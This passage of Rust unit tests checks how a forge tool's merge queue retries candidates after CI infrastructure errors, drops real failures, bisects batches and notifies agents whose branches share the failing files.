            let e = Entry { repo: "r".into(), git_ref: format!("refs/heads/agent/{b}"), by: "x".into(), on_behalf_of: None, added: String::new(), state: state.into(), why: String::new(), sha: None, base: None, head: None, approved: None, retests: 0, died: 0, id: 0, first: false };
            insert(&c, &e).unwrap();
        }
        let moved = first(&forge, &owner, "r", &["agent/c".into(), "agent/a".into(), "agent/d".into()]).unwrap();
        assert_eq!(moved, ["refs/heads/agent/c"], "only a queued entry moves");
        let open: Vec<String> = places(&forge).into_iter().map(|(_, r, n, _)| format!("{n} {r}")).collect();
        assert_eq!(open, ["1 refs/heads/agent/a", "2 refs/heads/agent/c", "3 refs/heads/agent/b"]);
        assert!(forge.audit_show("r").map_err(|e| format!("{e:?}")).unwrap().to_string().contains("merge_queue_first"));
    }

    #[test]
    fn an_old_merge_queue_file_is_imported_once() {
        let d = tempfile::tempdir().unwrap();
        let root = crate::config::Root::new(d.path());
        root.ensure().unwrap();
        let forge = Forge::new(root);
        let old = r#"[{"repo":"r","ref":"refs/heads/agent/x","by":"alex","added":"2026-11-29T10:00:00Z","state":"queued","why":"waiting its turn","sha":"aaaa"},
                      {"repo":"r","ref":"refs/heads/agent/y","by":"alex","added":"2026-11-29T09:00:00Z","state":"merged","why":"merged aaaa"}]"#;
        std::fs::write(d.path().join("merge-queue.json"), old).unwrap();
        let q = load(&forge).unwrap();
        assert_eq!(q.iter().map(|e| (e.git_ref.as_str(), e.state.as_str())).collect::<Vec<_>>(), [("refs/heads/agent/x", "queued"), ("refs/heads/agent/y", "merged")]);
        assert!(!d.path().join("merge-queue.json").exists());
        assert_eq!(load(&forge).unwrap().len(), 2, "imported once");
        // A change step makes is its own row's, nothing else's.
        let mut e = q[0].clone();
        e.state = "dropped".into();
        e.why = "test".into();
        save_changed(&forge, &[&e]).unwrap();
        let q = load(&forge).unwrap();
        assert_eq!((q[0].state.as_str(), q[1].state.as_str()), ("dropped", "merged"));
    }

    /// A failed CI run's note for `sha`: one job with `status`, its summary, and whether its failure
    /// was mf's own setup (mf-cgr).
    fn failed_note(f: &crate::testfx::Fx, sha: &str, run: u64, started: &str, jobs: serde_json::Value) {
        let n: crate::base::CiNote = serde_json::from_value(serde_json::json!({
            "status": "error", "run": run, "sha": sha, "ref": "refs/heads/agent/b", "started": started, "log": format!("mf ci log {run}"), "jobs": jobs,
        }))
        .unwrap();
        f.forge.write_ci_note(&f.bare, &n).unwrap();
    }

    /// A job that didn't pass, and whether mf's own setup was its failure.
    fn job(status: &str, summary: &str, mf_setup: bool) -> serde_json::Value {
        let mut j = serde_json::json!({ "job": "ci/test", "runs_on": "rust", "status": status, "summary": summary });
        if mf_setup {
            j["mf_setup"] = serde_json::json!(true);
        }
        j
    }

    /// The worker takes the candidate's spooled row and ends, as a run does before its verdict.
    fn worker_takes_the_row(f: &crate::testfx::Fx) {
        let c = crate::store::open(&f.forge.root.dir).unwrap();
        let (id, _) = crate::store::spool_claim(&c, "w", i64::MAX).unwrap().unwrap();
        crate::store::spool_done(&c, id).unwrap();
    }

    /// The queue's waits before running an errored candidate again pass (mf-gdya): when it first
    /// saw each errored run is moved back a day.
    fn infra_wait_passes(f: &crate::testfx::Fx) {
        let c = crate::store::open(&f.forge.root.dir).unwrap();
        c.execute("UPDATE queue_failure_seen SET at = at - 86400", []).unwrap();
    }

    #[test]
    fn a_candidate_that_failed_only_on_mfs_own_setup_is_run_again_after_a_backoff_and_never_dropped() {
        // mf-cgr: "packing the job" is mf's setup, not the job's, yet the queue dropped 69 wicket
        // candidates on it in one night. Such a run is no verdict on the candidate. mf-gdya: it is
        // run again as itself after 1, 3 and 9 minutes, then every 15, and never dropped (this
        // test said "a second one drops it" before mf-gdya).
        let f = fx();
        let head = f.commit("agent/b", Some("main"), "b");
        f.queue("agent/b");
        step(&f.forge).unwrap();
        assert_eq!(f.spooled(&head), 1, "its candidate is tested");
        worker_takes_the_row(&f);
        let packing = "mf: packing the job: tar: ./.mf-fetched.tar: file changed as we read it";
        failed_note(&f, &head, 1, "2999-01-01T00:00:00Z", serde_json::json!([job("error", packing, true)]));
        step(&f.forge).unwrap();
        let e = f.entry("agent/b");
        assert_eq!((e.state.as_str(), e.retests), ("rebased", 0), "not dropped, and not run again before its wait: {e:?}");
        assert!(e.why.contains("errored on infrastructure (run 1") && e.why.contains("run again at") && e.why.contains("1 of 3"), "{}", e.why);
        assert_eq!(f.spooled(&head), 0, "it waits a minute first");
        infra_wait_passes(&f);
        step(&f.forge).unwrap();
        let e = f.entry("agent/b");
        assert_eq!(e.retests, 1, "{e:?}");
        assert_eq!(f.spooled(&head), 1, "its candidate runs again");
        // While that run waits in the spool it is neither dropped nor spooled twice.
        step(&f.forge).unwrap();
        let e = f.entry("agent/b");
        assert_eq!(e.state, "rebased", "{e:?}");
        assert!(e.why.contains("waiting for a CI slot"), "{}", e.why);
        assert_eq!(f.spooled(&head), 1, "one row, not a second");
        // Three tries apart, then every 15 minutes, whatever the count: never dropped.
        for run in 2..=5u64 {
            worker_takes_the_row(&f);
            failed_note(&f, &head, run, &format!("2999-01-0{run}T00:00:00Z"), serde_json::json!([job("error", packing, true)]));
            step(&f.forge).unwrap();
            assert_eq!(f.spooled(&head), 0, "run {run}: it waits first");
            let e = f.entry("agent/b");
            assert_eq!(e.state, "rebased", "run {run}: {e:?}");
            if run >= 4 {
                assert!(e.why.starts_with(&format!("held: errored on infrastructure {run} times (last run {run}")) && e.why.contains("next try at") && e.why.contains("main moving") && e.why.contains("mf queue release --rerun"), "{}", e.why);
            }
            infra_wait_passes(&f);
            step(&f.forge).unwrap();
            assert_eq!((f.entry("agent/b").retests, f.spooled(&head)), (run as u32, 1), "run {run}: run again");
        }
        assert!(f.entry("agent/b").why.contains("every 15 min while it errors"), "{}", f.entry("agent/b").why);
    }

    #[test]
    fn a_held_candidate_keeps_the_time_it_was_first_seen_after_a_second_retry() {
        // mf-28z3 review M6: held_since is when the queue first saw the candidate error, not the
        // latest run's end, so a later retry does not reset how long it has been held.
        let f = fx();
        f.commit("agent/b", Some("main"), "b");
        f.queue("agent/b");
        step(&f.forge).unwrap();
        let cand = f.entry("agent/b").sha.expect("the candidate");
        worker_takes_the_row(&f);
        let packing = "mf: packing the job: tar: ./.mf-fetched.tar: file changed as we read it";
        let c = crate::store::open(&f.forge.root.dir).unwrap();
        let pass_only = |run: u64| {
            c.execute(
                "UPDATE queue_failure_seen SET at = at - 86400 WHERE repo = 'r' AND sha = ?1",
                rusqlite::params![format!("{cand}#infra-run-{run}")],
            )
            .unwrap();
        };
        for run in 1..=4u64 {
            if run > 1 {
                pass_only(run - 1);
                step(&f.forge).unwrap();
                worker_takes_the_row(&f);
            }
            failed_note(&f, &cand, run, &format!("2999-01-0{run}T00:00:00Z"), serde_json::json!([job("error", packing, true)]));
            step(&f.forge).unwrap();
        }
        assert!(f.entry("agent/b").why.starts_with("held: errored on infrastructure 4 times"), "{}", f.entry("agent/b").why);
        let first: i64 = c
            .query_row("SELECT at FROM queue_failure_seen WHERE repo = 'r' AND sha = ?1", rusqlite::params![format!("{cand}#infra-run-1")], |r| r.get(0))
            .unwrap();
        let first_rfc = chrono::DateTime::from_timestamp(first, 0).unwrap().format("%Y-%m-%dT%H:%M:%SZ").to_string();
        let held_since = || {
            let mut block = serde_json::json!({ "batch": [{ "why": f.entry("agent/b").why, "candidate": cand }] });
            crate::merge_queue::attach_held_since(&f.forge, "r", &mut block);
            block["batch"][0]["held_since"].as_str().map(str::to_string)
        };
        let api_held_since = || {
            let view = f.forge.merge_queue_known(Some("r")).unwrap();
            view["batch"]["batch"].as_array()?.iter().find(|e| e["candidate"].as_str() == Some(cand.as_str()))?["held_since"].as_str().map(str::to_string)
        };
        assert_eq!(held_since(), Some(first_rfc.clone()), "the first sighting, not the latest run's end");
        assert_eq!(api_held_since(), Some(first_rfc.clone()), "the merge queue view sends the first sighting");

        // Let the held wait pass and run it once more (run 5); held again, still since the first.
        pass_only(4);
        step(&f.forge).unwrap();
        worker_takes_the_row(&f);
        failed_note(&f, &cand, 5, "2999-01-05T00:00:00Z", serde_json::json!([job("error", packing, true)]));
        step(&f.forge).unwrap();
        let e = f.entry("agent/b");
        assert!(e.why.starts_with("held: errored on infrastructure 5 times"), "{}", e.why);
        assert_eq!(held_since(), Some(first_rfc.clone()), "a second retry keeps the time it was first seen");
        assert_eq!(api_held_since(), Some(first_rfc), "the merge queue view still sends the first sighting after a retry");
        let run5: i64 = c
            .query_row("SELECT at FROM queue_failure_seen WHERE repo = 'r' AND sha = ?1", rusqlite::params![format!("{cand}#infra-run-5")], |r| r.get(0))
            .unwrap();
        assert!(run5 > first, "the later run was seen later");
    }

    #[test]
    fn an_errored_batch_is_run_again_as_the_same_batch_never_searched_and_nothing_dropped() {
        // mf-gdya (Oval, 23 Dec): batch run 9130 failed on a gateway spawn timeout and was bisected;
        // 9136 likewise. A run that never got a box is retried, never bisected.
        let (f, got) = stuck_fixture();
        let c = crate::store::open(&f.forge.root.dir).unwrap();
        crate::store::identity_set(&c, "dev1", crate::wake::WICKET, "spiffe://t/z/wicket-dev/a/dev1").unwrap();
        let names = ["agent/mf-91-a", "agent/mf-92-b", "agent/mf-93-c"];
        for b in names {
            f.commit(b, Some("main"), b.rsplit('-').next().unwrap());
            crate::store::set_branch_owner(&c, "r", &format!("refs/heads/{b}"), "dev1").unwrap();
            f.queue(b);
        }
        step(&f.forge).unwrap();
        let sha = |i: usize| f.entry(names[i]).sha.unwrap();
        let (a, b, top) = (sha(0), sha(1), sha(2));
        assert_eq!(f.spooled(&top), 1, "the batch's top runs");
        worker_takes_the_row(&f);
        // Its box never started: wicket's gateway timed out on the spawn.
        let never = "gateway spawn: not started: timed out reading response from wicket.internal:8081";
        failed_note(&f, &top, 9130, "2999-01-01T00:00:00Z", serde_json::json!([job("error", never, false)]));
        f.main_green();
        for _ in 0..3 {
            step(&f.forge).unwrap();
        }
        assert_eq!((f.spooled(&a), f.spooled(&b)), (0, 0), "no search of the batch below its top");
        for n in names {
            let e = f.entry(n);
            assert_eq!(e.state, "rebased", "nothing dropped: {e:?}");
        }
        assert!(f.entry(names[2]).why.contains("errored on infrastructure (run 9130"), "{}", f.entry(names[2]).why);
        assert!(f.entry(names[2]).why.contains("run again at"), "it says what it waits for: {}", f.entry(names[2]).why);
        assert!(stuck_messages(&got, 0).iter().all(|m| m["body"]["kind"] != "batch_failed"), "an infrastructure error is no batch failure to own: {:?}", got.lock().unwrap());
        // Its wait passes: the same batch, the same top candidate, runs again.
        infra_wait_passes(&f);
        step(&f.forge).unwrap();
        assert_eq!(sha(2), top, "the same candidate");
        assert_eq!((f.spooled(&a), f.spooled(&b), f.spooled(&top)), (0, 0, 1), "the top runs again, not a half");
        // It passes now: the whole batch merges, nothing dropped.
        worker_takes_the_row(&f);
        let n: crate::base::CiNote = serde_json::from_value(serde_json::json!({
            "status": "pass", "run": 9131, "sha": top, "ref": "refs/heads/agent/mf-93-c", "started": "2999-01-02T00:00:00Z", "log": "mf ci log 9131",
            "jobs": [{ "job": "ci/test", "runs_on": "rust", "status": "pass" }],
        }))
        .unwrap();
        f.forge.write_ci_note(&f.bare, &n).unwrap();
        step(&f.forge).unwrap();
        for n in names {
            assert_eq!(f.entry(n).state, "merged", "{:?}", f.entry(n));
        }
    }

    #[test]
    fn a_search_step_that_errors_runs_again_and_a_real_failure_is_still_searched() {
        // mf-gdya: a real failure is searched as before; a step of that search whose run errored
        // is run again as itself, not read as a failure (which would blame the wrong half).
        let f = fx();
        let names = ["agent/mf-94-a", "agent/mf-95-b", "agent/mf-96-c"];
        for b in names {
            f.commit(b, Some("main"), b.rsplit('-').next().unwrap());
            f.queue(b);
        }
        step(&f.forge).unwrap();
        let sha = |i: usize| f.entry(names[i]).sha.unwrap();
        let (a, top) = (sha(0), sha(2));
        worker_takes_the_row(&f);
        a_failed_note(&f, &top, "refs/heads/agent/mf-96-c", 61, "step 3 (tests) failed: exit 101");
        f.main_green();
        for _ in 0..3 {
            step(&f.forge).unwrap();
        }
        let searching = f.spooled(&a);
        assert_eq!(searching, 1, "a real failure is searched: the lower half runs");
        worker_takes_the_row(&f);
        failed_note(&f, &a, 62, "2999-01-02T00:00:00Z", serde_json::json!([job("error", "gateway spawn: not started", false)]));
        step(&f.forge).unwrap();
        assert_eq!(f.entry(names[0]).state, "rebased", "an errored step blames nobody: {:?}", f.entry(names[0]));
        assert!(f.entry(names[0]).why.contains("errored on infrastructure (run 62"), "{}", f.entry(names[0]).why);
        infra_wait_passes(&f);
        step(&f.forge).unwrap();
        assert_eq!(f.spooled(&a), 1, "the same step runs again");
        for n in names {
            assert_ne!(f.entry(n).state, "dropped", "{:?}", f.entry(n));
        }
    }

    #[test]
    fn an_owner_rerun_runs_an_errored_candidate_again_now() {
        // mf-gdya: with no hold, `mf queue release --rerun` runs the candidates that wait to run
        // again after an infrastructure error now, audited; with none it is refused.
        let f = fx();
        let head = f.commit("agent/b", Some("main"), "b");
        f.queue("agent/b");
        assert!(hold::owner_release(&f.forge, &f.owner, "r", "gateway is back", true).is_err(), "nothing waits");
        step(&f.forge).unwrap();
        worker_takes_the_row(&f);
        failed_note(&f, &head, 1, "2999-01-01T00:00:00Z", serde_json::json!([job("error", "gateway spawn: not started", false)]));
        step(&f.forge).unwrap();
        assert_eq!(f.spooled(&head), 0, "it waits first");
        let v = hold::owner_release(&f.forge, &f.owner, "r", "gateway is back", true).unwrap();
        assert_eq!(v["ran"], serde_json::json!(["refs/heads/agent/b"]), "{v}");
        assert_eq!(f.spooled(&head), 1, "it runs again now");
        assert!(f.entry("agent/b").why.contains("gateway is back"), "{}", f.entry("agent/b").why);
    }

    /// A job whose box, and its retry, died after the job had started (mf-gdya review).
    fn died_twice() -> serde_json::Value {
        let mut j = job("error", "its box ended for the infrastructure's sake twice: first its box ended without a status: killed; then, retried, its box ended without a status: killed", false);
        j["infra"] = serde_json::json!("died-twice");
        j
    }

    /// Runs `head`'s candidate, errored with `jobs`, until it is no longer run again for it: each
    /// time the worker takes its row, its run errors and its wait passes. Returns how many runs.
    fn error_until_not_rerun(f: &crate::testfx::Fx, head: &str, first_run: u64, jobs: impl Fn() -> serde_json::Value) -> u64 {
        let mut runs = 0;
        while f.spooled(head) == 1 && runs < 10 {
            worker_takes_the_row(f);
            failed_note(f, head, first_run + runs, &format!("2999-01-{:02}T00:00:00Z", runs + 1), serde_json::json!([jobs()]));
            runs += 1;
            step(&f.forge).unwrap();
            infra_wait_passes(f);
            step(&f.forge).unwrap();
        }
        runs
    }

    #[test]
    fn a_candidate_whose_box_dies_after_starting_is_run_again_three_times_then_dropped_as_its_failure() {
        // mf-gdya review: a box killed twice after its job started may be the branch's own doing
        // (killing its bootstrap, a fork bomb): run again after 1, 3 and 9 minutes, then a failure,
        // dropped alone with both ends named. Retried forever, it would stall its repo's queue.
        let f = fx();
        let head = f.commit("agent/b", Some("main"), "b");
        f.queue("agent/b");
        step(&f.forge).unwrap();
        let cand = f.entry("agent/b").sha.unwrap();
        assert_eq!(f.spooled(&cand), 1);
        let runs = error_until_not_rerun(&f, &cand, 1, died_twice);
        assert_eq!(runs, 4, "the first run and three more");
        let e = f.entry("agent/b");
        assert_eq!(e.state, "dropped", "{e:?}");
        assert!(e.why.contains("its box died after its job started on 4 runs") && e.why.contains("first its box ended") && e.why.contains("then, retried,"), "{}", e.why);
        let _ = head;
    }

    #[test]
    fn a_batch_whose_box_dies_after_starting_is_searched_after_three_runs_and_the_other_two_merge() {
        // mf-gdya review: in a batch of three, the middle branch kills its box. The top errors four
        // times (three runs again), then is a failure: the search finds the middle branch, and the
        // two others merge.
        let f = fx();
        let names = ["agent/mf-97-a", "agent/mf-98-b", "agent/mf-99-c"];
        for b in names {
            f.commit(b, Some("main"), b.rsplit('-').next().unwrap());
            f.queue(b);
        }
        f.main_green();
        step(&f.forge).unwrap();
        let top = f.entry(names[2]).sha.unwrap();
        assert_eq!(f.spooled(&top), 1, "the batch's top runs");
        assert_eq!(error_until_not_rerun(&f, &top, 100, died_twice), 4, "the top runs four times");
        // Every run that holds b dies after starting; the rest pass.
        let mut run = 200;
        for _ in 0..40 {
            let open: Vec<(String, String)> = names.iter().map(|n| f.entry(n)).filter(|e| e.open()).filter_map(|e| e.sha.clone().map(|s| (e.git_ref.clone(), s))).collect();
            let Some((git_ref, cand)) = open.iter().find(|(_, s)| f.spooled(s) == 1).cloned() else {
                step(&f.forge).unwrap();
                infra_wait_passes(&f);
                step(&f.forge).unwrap();
                if !names.iter().any(|n| f.entry(n).open()) {
                    break;
                }
                continue;
            };
            worker_takes_the_row(&f);
            run += 1;
            // A candidate holds b when b is open and at or below it in the queue.
            let b = f.entry(names[1]);
            let holds_b = b.open() && open.iter().position(|(r, _)| *r == git_ref) >= open.iter().position(|(r, _)| *r == b.git_ref);
            if holds_b {
                failed_note(&f, &cand, run, &format!("2999-02-01T00:{:02}:00Z", run % 60), serde_json::json!([died_twice()]));
            } else {
                f.note_on(&cand, &git_ref, "pass", run, &format!("2999-02-01T00:{:02}:00Z", run % 60));
            }
            step(&f.forge).unwrap();
            infra_wait_passes(&f);
            step(&f.forge).unwrap();
        }
        let states: Vec<String> = names.iter().map(|n| f.entry(n).state).collect();
        assert_eq!(states, ["merged", "dropped", "merged"], "{:?}", names.iter().map(|n| f.entry(n)).collect::<Vec<_>>());
    }

    #[test]
    fn a_run_with_a_real_failure_beside_an_infrastructure_error_is_searched() {
        // mf-gdya: a real failure mixed with an error is a failure, so its batch is searched.
        let f = fx();
        let names = ["agent/mf-81-a", "agent/mf-82-b", "agent/mf-83-c"];
        for b in names {
            f.commit(b, Some("main"), b.rsplit('-').next().unwrap());
            f.queue(b);
        }
        f.main_green();
        step(&f.forge).unwrap();
        let (a, top) = (f.entry(names[0]).sha.unwrap(), f.entry(names[2]).sha.unwrap());
        worker_takes_the_row(&f);
        let mut never = job("error", "starting the job's box: gateway spawn: not started", false);
        never["job"] = serde_json::json!("ci/lint");
        never["infra"] = serde_json::json!("not-started");
        failed_note(&f, &top, 71, "2999-01-01T00:00:00Z", serde_json::json!([job("fail", "step 3 (tests) failed: exit 101", false), never]));
        for _ in 0..3 {
            step(&f.forge).unwrap();
        }
        assert_eq!(f.spooled(&a), 1, "searched: the lower half runs");
        assert_eq!(f.spooled(&top), 0, "the top isn't run again as an infrastructure error");
        assert!(!f.entry(names[2]).why.contains("errored on infrastructure"), "{}", f.entry(names[2]).why);
    }

    #[test]
    fn a_candidate_whose_job_waited_out_its_wait_for_room_is_run_again_not_dropped() {
        // mf-gdya review: ROOM_WAIT_MAX's "not run: no node had room" never started its box. Its
        // note says not-started (and an older note, by its words): run again, never dropped.
        for typed in [true, false] {
            let f = fx();
            f.commit("agent/b", Some("main"), "b");
            f.queue("agent/b");
            f.main_green();
            step(&f.forge).unwrap();
            let cand = f.entry("agent/b").sha.unwrap();
            worker_takes_the_row(&f);
            let mut j = job("error", "not run: no node had room for its box in 720 min (no room on this node for a 4g box); mf ci run asks again", false);
            if typed {
                j["infra"] = serde_json::json!("not-started");
            }
            failed_note(&f, &cand, 1, "2999-01-01T00:00:00Z", serde_json::json!([j]));
            step(&f.forge).unwrap();
            infra_wait_passes(&f);
            step(&f.forge).unwrap();
            let e = f.entry("agent/b");
            assert_ne!(e.state, "dropped", "typed {typed}: {e:?}");
            assert_eq!(f.spooled(&cand), 1, "typed {typed}: run again: {}", e.why);
        }
    }

    #[test]
    fn died_twice_runs_are_counted_apart_from_not_started_ones() {
        // mf-gdya review: three not-started runs (a gateway outage), then one whose box died after
        // its job started, is not a failure at once: only died-twice runs bound it.
        let f = fx();
        f.commit("agent/b", Some("main"), "b");
        f.queue("agent/b");
        f.main_green();
        step(&f.forge).unwrap();
        let cand = f.entry("agent/b").sha.unwrap();
        let never = || {
            let mut j = job("error", "starting the job's box: gateway spawn: not started", false);
            j["infra"] = serde_json::json!("not-started");
            j
        };
        let n = std::cell::Cell::new(0);
        let runs = error_until_not_rerun(&f, &cand, 1, || {
            n.set(n.get() + 1);
            if n.get() <= 3 { never() } else { died_twice() }
        });
        assert_eq!(runs, 7, "three not-started runs, then the died-twice run and three more");
        let e = f.entry("agent/b");
        assert_eq!(e.state, "dropped", "{e:?}");
        assert!(e.why.contains("its box died after its job started on 4 runs"), "{}", e.why);
    }

    #[test]
    fn an_error_that_is_not_the_infrastructures_is_dropped() {
        // mf-gdya review: a missing LFS object (or a box cut off REQUEUE_MAX times) errors the job
        // but is the branch's own: dropped as before, never run again every 15 minutes.
        let f = fx();
        let head = f.commit("agent/b", Some("main"), "b");
        f.queue("agent/b");
        f.main_green();
        step(&f.forge).unwrap();
        let cand = f.entry("agent/b").sha.unwrap();
        worker_takes_the_row(&f);
        failed_note(&f, &cand, 1, "2999-01-01T00:00:00Z", serde_json::json!([job("error", "lfs: big.bin (oid 1234abcd): its object is missing from the store: push it with git lfs push", false)]));
        step(&f.forge).unwrap();
        let e = f.entry("agent/b");
        assert_eq!(e.state, "dropped", "{e:?}");
        assert!(e.why.contains("its object is missing"), "{}", e.why);
        assert_eq!(f.spooled(&cand), 0);
        let _ = head;
    }

    #[test]
    fn a_search_whose_top_errored_on_a_spawn_before_the_field_runs_the_top_again_and_drops_nobody() {
        // mf-gdya review, run 9239's shape after deploy: a note from before JobResult::infra, its
        // top errored on a gateway spawn timeout, a search step below it pending. The top runs again
        // as itself, the step below doesn't decide, and nobody is dropped.
        let f = fx();
        let names = ["agent/mf-84-a", "agent/mf-85-b", "agent/mf-86-c"];
        for b in names {
            f.commit(b, Some("main"), b.rsplit('-').next().unwrap());
            f.queue(b);
        }
        f.main_green();
        step(&f.forge).unwrap();
        let (a, top) = (f.entry(names[0]).sha.unwrap(), f.entry(names[2]).sha.unwrap());
        worker_takes_the_row(&f);
        let spawn = "starting the job's box: gateway spawn (http://wicket.internal:8081/mcp): http://wicket.internal:8081/mcp: Network Error: timed out reading response";
        failed_note(&f, &top, 9239, "2999-01-01T00:00:00Z", serde_json::json!([job("error", spawn, false)]));
        // The search had begun below it: its first step's run is queued (no verdict yet).
        f.note_on(&a, "refs/heads/agent/mf-84-a", "running", 9240, "2999-01-01T00:01:00Z");
        for _ in 0..3 {
            step(&f.forge).unwrap();
        }
        infra_wait_passes(&f);
        step(&f.forge).unwrap();
        assert_eq!(f.spooled(&top), 1, "the top runs again as itself");
        for n in names {
            assert_eq!(f.entry(n).state, "rebased", "nobody dropped: {:?}", f.entry(n));
        }
        assert!(f.entry(names[2]).why.contains("errored on infrastructure (run 9239"), "{}", f.entry(names[2]).why);
    }

    /// The fixture with a gateway, and "alex" (who queues in these tests) and "dev1" (the author)
    /// linked as wicket identities. dev1 asked for review of `branch`.
    fn notice_fixture(branch: &str) -> (crate::testfx::Fx, std::sync::Arc<std::sync::Mutex<Vec<serde_json::Value>>>) {
        let f = fx();
        let (url, got) = stuck_gateway();
        std::fs::write(&f.forge.root.config, format!("[wake]\ngateway = \"{url}\"\n")).unwrap();
        let c = crate::store::open(&f.forge.root.dir).unwrap();
        crate::store::identity_set(&c, &f.owner.actor(), crate::wake::WICKET, "spiffe://t/z/wicket-review/a/reviewer").unwrap();
        crate::store::identity_set(&c, "dev1", crate::wake::WICKET, "spiffe://t/z/wicket-dev/a/dev1").unwrap();
        // Someone else pushed it last: the owner is who asked for review, not the last pusher.
        crate::store::set_branch_owner(&c, "r", &format!("refs/heads/{branch}"), "someone-else").unwrap();
        crate::store::identity_set(&c, "someone-else", crate::wake::WICKET, "spiffe://t/z/x/a/someone-else").unwrap();
        (f, got)
    }

    fn dev1() -> Principal {
        Principal { user: "alex".into(), role: Role::Agent, agent: Some("dev1".into()), repos: None, read_repos: None, expires: None, read_only: false, push: None, no_merge: false }
    }

    #[test]
    fn a_conflict_drop_tells_the_queuer_and_the_branchs_owner_through_wicket() {
        // mf-wbi.1: five approved branches sat dropped and no developer heard: the notice went to the
        // token's user. It goes to the agent that queued the branch and the one that asked for review.
        let (f, got) = notice_fixture("agent/mf-9-c");
        f.commit_file("agent/mf-9-c", Some("main"), "c.txt", "mine");
        f.forge.request_review(&dev1(), "r", "agent/mf-9-c", None, None).unwrap();
        f.commit_file("main", Some("main"), "c.txt", "main's");
        f.queue("agent/mf-9-c");
        for _ in 0..3 {
            step(&f.forge).unwrap();
        }
        let e = f.entry("agent/mf-9-c");
        assert_eq!(e.state, "dropped", "{e:?}");
        assert!(e.why.contains("conflicts with main"), "{}", e.why);
        stuck_messages(&got, 2);
        std::thread::sleep(Duration::from_millis(300));
        let mut to: Vec<(String, String)> = got.lock().unwrap().iter().map(|m| (m["to"].as_str().unwrap().to_string(), m["body"]["you"].as_str().unwrap_or("").to_string())).collect();
        to.sort();
        assert_eq!(to, vec![("spiffe://t/z/wicket-dev/a/dev1".to_string(), "owner".to_string()), ("spiffe://t/z/wicket-review/a/reviewer".to_string(), "queuer".to_string())], "{:?}", got.lock().unwrap());
        let b = &got.lock().unwrap()[0]["body"];
        assert_eq!(b["kind"], "queue_dropped");
        assert_eq!(b["owner"], "dev1");
        assert_eq!(b["queued_by"], f.owner.actor());
        assert!(b["why"].as_str().unwrap().contains("conflicts with main"), "{b}");
        assert_eq!(b["told"].as_array().unwrap().len(), 2, "it says who it went to: {b}");
    }

    /// mf-gey1: a gateway, and each named branch owned by its own linked agent (spiffe://t/a/<slug>),
    /// so a test can tell who heard what.
    fn nearby_fixture(branches: &[&str]) -> (crate::testfx::Fx, std::sync::Arc<std::sync::Mutex<Vec<serde_json::Value>>>) {
        let f = fx();
        // main's own run passed ci/test: a candidate's failure is its own and is dropped at once,
        // not first compared with a run of main alone (mf-zy1d's hold).
        let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
        let green: crate::base::CiNote = serde_json::from_value(serde_json::json!({
            "status": "pass", "run": 1, "sha": main, "ref": MAIN, "started": "2999-01-01T00:00:00Z", "log": "mf ci log 1",
            "jobs": [{ "job": "ci/test", "runs_on": "rust", "status": "pass" }],
        }))
        .unwrap();
        f.forge.write_ci_note(&f.bare, &green).unwrap();
        let (url, got) = stuck_gateway();
        std::fs::write(&f.forge.root.config, format!("[wake]\ngateway = \"{url}\"\n")).unwrap();
        let c = crate::store::open(&f.forge.root.dir).unwrap();
        for b in branches {
            let who = b.trim_start_matches("agent/");
            crate::store::set_branch_owner(&c, "r", &format!("refs/heads/{b}"), who).unwrap();
            crate::store::identity_set(&c, who, crate::wake::WICKET, &format!("spiffe://t/a/{who}")).unwrap();
        }
        (f, got)
    }

    /// The `queue_failed_nearby` notices sent, by recipient (sorted), once the gateway has had a moment.
    /// The queue_failed_nearby notices sent, once `n` have arrived (up to 30 s: they go out on a
    /// thread of their own, which a loaded CI box may run late), then a moment more so an extra one
    /// still shows. With `n` 0, that moment alone.
    fn nearby(got: &std::sync::Arc<std::sync::Mutex<Vec<serde_json::Value>>>, n: usize) -> Vec<(String, serde_json::Value)> {
        let count = || got.lock().unwrap().iter().filter(|m| m["body"]["kind"] == "queue_failed_nearby").count();
        let deadline = std::time::Instant::now() + Duration::from_secs(30);
        while count() < n && std::time::Instant::now() < deadline {
            std::thread::sleep(Duration::from_millis(50));
        }
        std::thread::sleep(Duration::from_millis(600));
        let mut v: Vec<(String, serde_json::Value)> = got.lock().unwrap().iter().filter(|m| m["body"]["kind"] == "queue_failed_nearby").map(|m| (m["to"].as_str().unwrap().to_string(), m["body"].clone())).collect();
        v.sort_by(|a, b| a.0.cmp(&b.0));
        v
    }

    #[test]
    fn a_branch_named_as_a_queue_failure_tells_every_open_branch_sharing_its_files_wherever_it_is() {
        // mf-gey1 (Alex): a candidate's run failed on its own, so the queue knows whose it is. Every
        // open branch that changes one of its files hears it, in a few lines: one behind it in the
        // queue, one in review, one not queued; which branch, the failing test, the shared file. A
        // branch sharing no file, and the failed branch's own agent, get no such notice.
        let names = ["agent/mf-50-x", "agent/mf-51-behind", "agent/mf-52-review", "agent/mf-53-loose", "agent/mf-54-apart"];
        let (f, got) = nearby_fixture(&names);
        let x = f.commit_file("agent/mf-50-x", Some("main"), "shared.rs", "x");
        f.commit_file("agent/mf-51-behind", Some("main"), "shared.rs", "behind");
        f.commit_file("agent/mf-52-review", Some("main"), "shared.rs", "review");
        f.commit_file("agent/mf-53-loose", Some("main"), "shared.rs", "loose");
        f.commit_file("agent/mf-54-apart", Some("main"), "apart.txt", "apart");
        f.forge.request_review(&f.owner, "r", "agent/mf-52-review", None, None).unwrap();
        f.queue("agent/mf-50-x");
        step(&f.forge).unwrap();
        assert_eq!(f.entry("agent/mf-50-x").sha.as_deref(), Some(x.as_str()), "x is its own candidate");
        // Queued while x's run goes: behind it, in the next batch.
        f.queue("agent/mf-51-behind");
        f.queue("agent/mf-54-apart");
        step(&f.forge).unwrap();
        worker_takes_the_row(&f);
        let test = crate::ci::FailedTest { test: "tests::shared_breaks".into(), classname: None, file: Some("shared.rs".into()), line: Some(3) };
        crate::prior_failures::record_end(&f.forge.root.dir, "r", "refs/heads/agent/mf-50-x", &x, true, 71, "ci/test", "fail", &[test]).unwrap();
        let mut n = job("fail", "step 3 (tests) failed: exit 101", false);
        n["status"] = serde_json::json!("fail");
        failed_note(&f, &x, 71, "2999-01-01T00:00:00Z", serde_json::json!([n]));
        step(&f.forge).unwrap();
        assert_eq!(f.entry("agent/mf-50-x").state, "dropped");
        let told = nearby(&got, 3);
        let to: Vec<&str> = told.iter().map(|(t, _)| t.as_str()).collect();
        assert_eq!(to, ["spiffe://t/a/mf-51-behind", "spiffe://t/a/mf-52-review", "spiffe://t/a/mf-53-loose"], "behind, in review and unqueued; not apart, not x: {told:?}");
        for (_, b) in &told {
